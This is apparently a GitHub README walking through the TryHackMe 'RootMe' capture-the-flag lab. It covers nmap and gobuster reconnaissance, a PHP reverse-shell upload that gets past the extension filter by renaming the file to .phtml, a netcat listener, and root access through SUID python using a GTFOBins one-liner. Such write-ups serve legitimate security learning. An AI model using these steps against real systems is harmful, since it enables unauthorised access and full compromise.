# Solve-CTF-Root-Me-THM-Room


<img width="1360" height="647" alt="image" src="https://github.com/user-attachments/assets/bcef8f3d-2e1a-43b0-b7f3-4d5392618f72" />


---
 - **Task 1:Deploy the machine**
 - click "Start Lab Machine" and wait for one minute .

<img width="1342" height="309" alt="image" src="https://github.com/user-attachments/assets/26ced77d-c367-4bc7-be3f-2e721cfc992d" />

---

 - then you find Target IP .
 - Before starting the test, ensure that a Virtual Private Network (VPN) is enabled.
***OpenVPN (Advanced)***
Use your own device and tools

**1.Install OpenVPN**
Download the appropriate OpenVPN application for your operating system, or install it via the command-line interface (Terminal).
Setting up OpenVPN

**2.Download the configuration file**
This file connects your OpenVPN software to the TryHackMe network.
[Download configuration file](https://tryhackme.com/access)

---
 - **Task 2:Reconnaissance**
 - scan the machine use nmap tool : ```nmap -sV MACHINE_IP```
 - you will find two ports 22 and 80 open.
 - the version of Apache is ```2.4.41``` .
 - the service is running in port 22 is ```ssh``` .
 - Find directories on the web server using the GoBuster tool.
 - use the command : ```gobuster dir -u http://MACHINE_IP/ -w common.txt``` .
 - the hidden directory is : ```/panel/``` .
---
 - **Task 3:Getting a shell**
 - go to ```http://MACHINE_IP/panel/``` and you will find a place upload files.
 - go to ```https://github.com/pentestmonkey/php-reverse-shell/``` .
 - download the file ```php-reverse-shell.php``` .
 - on terminal use this command to extract your ip address :
```ip -4 addr show tun0```
 - open the file:
```
$ip = '127.0.0.1';  // CHANGE THIS TO YOUR IP 
$port = 1234;       // CHANGE THIS OR KEEP IT
```
 - on terminal use this command ```nc -lvnp 1234``` to keep your device in listening mode.
 - This helps us activate a reverse shell on the target machine.
 - upload the file(php-reverse-shell.php) in ```http://MACHINE_IP/panel/``` .
 - an error message will appear on the page.
 - this means there is a filter screens files ending in *.php .
 - so we will modify the file to (php-reverse-shell.phtml) to bypass the filter.
 - now upload the file in ```http://MACHINE_IP/panel/``` .
 - a success message will appear on the page.
 - then click the button ```Veja!``` or go to ```http://MACHINE_IP/uploads/php-reverse-shell.phtml```.
 - Return to the terminal, and you will see that the connection to the target server has been successful .
 - use the tool ```find``` to find the path of the file user.txt:
``` find / -type f -iname "user.txt" ```
 - use : ```cat PATH_YOU_FIND/user.txt``` You will find the flag.
---
 - **Task 4:Privilege escalation**
 - search for files with SUID permissions using the find tool.
 - use the command :
```
find / -type f -perm -4000 2>/dev/null
```
 - you will find several files, the weird file is ```/usr/bin/python```.
 - after finding the python file, go to GTFOBins .
 - search for python in the search bar.
 - click on the SUID tab on the first title *Shell*.
 - copy the command shown on the website:
```python -c 'import os; os.execl("/bin/sh", "sh", "-p")'```
 - run the command using the python executable that has the SUID permission.
 - you will get a root shell.
 - use the command ```whoami``` the output should be root.
 - now search for the file root.txt and read it to find the final flag.

```find / -type f -iname "root.txt"```

this command to find the path of the file root.txt .

```cat PATH_YOU_FIND/root.txt```

you will see the flag!.

[BLack Bart THM](https://tryhackme.com/p/BLackBart)

---

**💡 Note:**

Don't be afraid to get stuck or spend hours solving a challenge. Every mistake is an opportunity to learn something new.

Try to understand every step instead of blindly copying commands from write-ups. The goal is not just to capture the flag, but to become a better hacker.

**Keep learning, keep practicing, and never give up!**
